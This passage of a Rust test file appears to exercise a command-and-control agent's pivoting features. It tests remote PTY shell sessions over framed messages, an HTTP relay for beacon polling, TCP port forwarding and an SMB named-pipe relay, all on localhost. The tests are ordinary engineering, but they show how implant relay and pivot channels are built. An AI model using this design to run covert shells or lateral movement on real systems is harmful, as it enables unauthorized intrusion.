    while tokio::time::Instant::now() < deadline {
        for (id, body) in decode_pivot_frames(&mgr.drain_outbound(64, 1 << 20)) {
            if id == 3 {
                if let pb::pivot_message::Body::Data(d) = body {
                    out_bytes.extend_from_slice(&d.data);
                }
            }
        }
        if String::from_utf8_lossy(&out_bytes).contains("pty-hello-rs") {
            found = true;
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert!(found, "pty output did not contain marker; got {} bytes", out_bytes.len());
    mgr.handle_frame(pivot_frame(
        3,
        pb::pivot_message::Body::PtyResize(pb::PivotPtyResize { cols: 120, rows: 40 }),
        3,
    ));
    tokio::time::sleep(Duration::from_millis(50)).await;
    mgr.handle_frame(pivot_frame(
        3,
        pb::pivot_message::Body::Close(pb::PivotClose { is_reset: true, half_close: false }),
        4,
    ));
    let deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    while mgr.active() != 0 && tokio::time::Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(mgr.active(), 0);
    assert_eq!(mgr.pty_active(), 0);
}

#[cfg(not(any(windows, target_os = "linux")))]
#[tokio::test]
async fn pivot_pty_stream_unsupported_platform_reports_error() {
    use std::sync::Arc;
    let mgr = Arc::new(crate::pivot::PivotManager::new());
    mgr.handle_frame(pivot_frame(
        3,
        pb::pivot_message::Body::Open(pb::PivotOpen { protocol: "pty".into(), ..Default::default() }),
        1,
    ));
    let mut seen = Vec::new();
    assert!(collect_pivot_until(&mgr, &mut seen, 2000, |s| s.iter().any(|(id, b)| *id == 3
        && matches!(b, pb::pivot_message::Body::OpenResult(r) if !r.ok))).await);
}

#[tokio::test]
async fn relay_manager_tcp_round_trip_and_limits() {
    use std::sync::Arc;
    use std::time::Duration;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let mgr = Arc::new(crate::relay::RelayManager::new());
    assert!(mgr.start_tcp("bad-address").is_err());
    let addr = mgr.start_tcp("127.0.0.1:0").unwrap();
    assert!(mgr.start_tcp("127.0.0.1:0").is_err(), "duplicate listener key must be rejected");

    let mut client = tokio::net::TcpStream::connect(&addr).await.unwrap();
    let req_body = b"sealed-poll-body";
    let req = format!(
        "POST /v1/poll?x=1 HTTP/1.1\r\nHost: pipe.local\r\nContent-Type: application/x-protobuf\r\nX-CS-Transport: tid-42\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
        req_body.len()
    );
    client.write_all(req.as_bytes()).await.unwrap();
    client.write_all(req_body).await.unwrap();

    // The relay handler turns the local HTTP request into a RELAY frame.
    let mut req_msg = None;
    let deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    while tokio::time::Instant::now() < deadline {
        for b in decode_relay_frames(&mgr.drain_outbound(64, 1 << 20)) {
            if let pb::relay_message::Body::Request(r) = b {
                req_msg = Some(r);
                break;
            }
        }
        if req_msg.is_some() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let req_msg = req_msg.expect("no relay request frame");
    assert_eq!(req_msg.method, "POST");
    assert_eq!(req_msg.path, "/v1/poll?x=1");
    assert_eq!(req_msg.headers.get("X-CS-Transport").map(|s| s.as_str()), Some("tid-42"));
    assert_eq!(req_msg.headers.get("Host").map(|s| s.as_str()), Some("pipe.local"));
    assert_eq!(req_msg.body, req_body);

    let mut resp_headers = std::collections::HashMap::new();
    resp_headers.insert("Content-Type".to_string(), "application/json".to_string());
    mgr.handle_frame(relay_frame(
        pb::relay_message::Body::Response(pb::RelayHttpResponse {
            request_id: req_msg.request_id,
            status_code: 200,
            headers: resp_headers,
            body: b"{\"ok\":true}".to_vec(),
            error: String::new(),
        }),
        2,
    ));
    let mut raw = Vec::new();
    tokio::time::timeout(Duration::from_secs(3), client.read_to_end(&mut raw))
        .await
        .unwrap()
        .unwrap();
    let text = String::from_utf8_lossy(&raw).to_string();
    assert!(text.starts_with("HTTP/1.1 200 OK\r\n"), "response={text}");
    assert!(text.to_ascii_lowercase().contains("content-type: application/json"), "response={text}");
    assert!(text.ends_with("{\"ok\":true}"), "response={text}");
    assert!(!mgr.busy());

    // An oversized body is rejected with 413 without emitting a RELAY frame.
    let mut big = tokio::net::TcpStream::connect(&addr).await.unwrap();
    big.write_all(b"POST /v1/poll HTTP/1.1\r\nHost: x\r\nContent-Length: 2097153\r\n\r\n")
        .await
        .unwrap();
    let mut raw = Vec::new();
    tokio::time::timeout(Duration::from_secs(3), big.read_to_end(&mut raw))
        .await
        .unwrap()
        .unwrap();
    let text = String::from_utf8_lossy(&raw);
    assert!(text.contains("413") && text.contains("relay body too large"), "response={text}");

    // close_all tears down listeners and fails pending roundtrips with 503.
    let mut pending_client = tokio::net::TcpStream::connect(&addr).await.unwrap();
    pending_client
        .write_all(b"GET /v1/ws HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
        .await
        .unwrap();
    let deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    let mut queued = false;
    while tokio::time::Instant::now() < deadline && !queued {
        for b in decode_relay_frames(&mgr.drain_outbound(64, 1 << 20)) {
            if let pb::relay_message::Body::Request(r) = b {
                if r.path == "/v1/ws" {
                    queued = true;
                }
            }
        }
        if !queued {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    }
    assert!(queued, "pending relay request was not emitted");
    mgr.close_all();
    let mut raw = Vec::new();
    tokio::time::timeout(Duration::from_secs(3), pending_client.read_to_end(&mut raw))
        .await
        .unwrap()
        .unwrap();
    let text = String::from_utf8_lossy(&raw);
    assert!(text.contains("503"), "response={text}");
    tokio::time::sleep(Duration::from_millis(150)).await;
    assert!(tokio::net::TcpStream::connect(&addr).await.is_err());
}

#[tokio::test]
async fn p2p_listen_capability_tcp_forward_and_validation() {
    let _guard = P2P_GLOBAL_TEST_LOCK.lock().unwrap();
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let (port, _echo) = spawn_echo_server().await;
    let target = format!("127.0.0.1:{port}");
    let params = serde_json::json!({
        "listen": "127.0.0.1:0",
        "target": target,
        "transport": "tcp"
    })
    .to_string();
    let res = crate::capability::execute("linux.p2p_listen", params.as_bytes())
        .await
        .expect("p2p listen");
    assert_eq!(res.payload_type, "cyberstrike.v1.P2PListenResult");
    let out = pb::P2pListenResult::decode(res.payload.as_slice()).unwrap();
    assert!(!out.listen_addr.is_empty());
    assert_eq!(out.target, target);
    let mut client = tokio::net::TcpStream::connect(&out.listen_addr).await.unwrap();
    client.write_all(b"p2p-hello").await.unwrap();
    let mut buf = [0u8; 9];
    tokio::time::timeout(std::time::Duration::from_secs(3), client.read_exact(&mut buf))
        .await
        .unwrap()
        .unwrap();
    assert_eq!(&buf, b"p2p-hello");
    drop(client);

    let err = crate::capability::execute("linux.p2p_listen", b"{}").await.err().expect("missing listen");
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = crate::capability::execute("linux.p2p_listen", br#"{"listen":"127.0.0.1:0","transport":"tcp"}"#)
        .await
        .err()
        .expect("missing target");
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = crate::capability::execute(
        "linux.p2p_listen",
        br#"{"listen":"127.0.0.1:0","target":"127.0.0.1:1","transport":"bogus"}"#,
    )
    .await
    .err()
    .expect("bad transport");
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = crate::capability::execute("linux.p2p_listen", br#"{"listen":"bad-addr","target":"127.0.0.1:1"}"#)
        .await
        .err()
        .expect("bad listen");
    assert_eq!(err.code, pb::SemanticErrorCode::Internal);

    // transport=relay starts the global L3 RELAY listener and returns l3-relay.
    let res = crate::capability::execute("linux.p2p_listen", br#"{"listen":"127.0.0.1:0","transport":"relay"}"#)
        .await
        .expect("relay listen");
    let out = pb::P2pListenResult::decode(res.payload.as_slice()).unwrap();
    assert_eq!(out.target, "l3-relay");
    assert!(!out.listen_addr.is_empty());
    let err = crate::capability::execute("linux.p2p_listen", br#"{"listen":"127.0.0.1:0","transport":"relay"}"#)
        .await
        .err()
        .expect("duplicate relay listen");
    assert_eq!(err.code, pb::SemanticErrorCode::Internal);
    crate::relay::global().close_all();
}

#[cfg(windows)]
#[tokio::test]
async fn p2p_listen_pipe_relay_round_trip() {
    let _guard = P2P_GLOBAL_TEST_LOCK.lock().unwrap();
    let name = format!("cs-rs-test-pipe-{}", std::process::id());
    let params = serde_json::json!({"listen": name, "transport": "pipe"}).to_string();
    let res = crate::capability::execute("linux.p2p_listen", params.as_bytes())
        .await
        .expect("pipe listen");
    let out = pb::P2pListenResult::decode(res.payload.as_slice()).unwrap();
    assert_eq!(out.target, "smb-named-pipe");
    assert_eq!(out.listen_addr, format!("\\\\.\\pipe\\{name}"));
    let mgr = crate::relay::global().clone();
    let responder = tokio::spawn(async move {
        let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(5);
        loop {
            for b in decode_relay_frames(&mgr.drain_outbound(64, 1 << 20)) {
                if let pb::relay_message::Body::Request(req) = b {
                    assert_eq!(req.method, "POST");
                    assert_eq!(req.path, "/v1/poll");
                    assert_eq!(req.body, b"sealed-body");
                    let mut headers = std::collections::HashMap::new();
                    headers.insert("X-Test".to_string(), "1".to_string());
                    mgr.handle_frame(relay_frame(
                        pb::relay_message::Body::Response(pb::RelayHttpResponse {
                            request_id: req.request_id,
                            status_code: 200,
                            headers,
                            body: b"pipe-reply".to_vec(),
                            error: String::new(),
                        }),
                        9,
                    ));
                    return;
                }
            }
            if tokio::time::Instant::now() >= deadline {
                panic!("no relay request over pipe");
            }
            tokio::time::sleep(std::time::Duration::from_millis(10)).await;
        }
    });
    let name2 = name.clone();
    let (data, status) = tokio::task::spawn_blocking(move || {
        crate::pipe::pipe_http_exchange(&name2, "/v1/poll", b"sealed-body", Some("tid-7"))
    })
    .await
    .unwrap()
    .expect("pipe exchange");
    assert_eq!(status, 200);
    assert_eq!(data, b"pipe-reply");
    responder.await.unwrap();
    crate::relay::global().close_all();
}
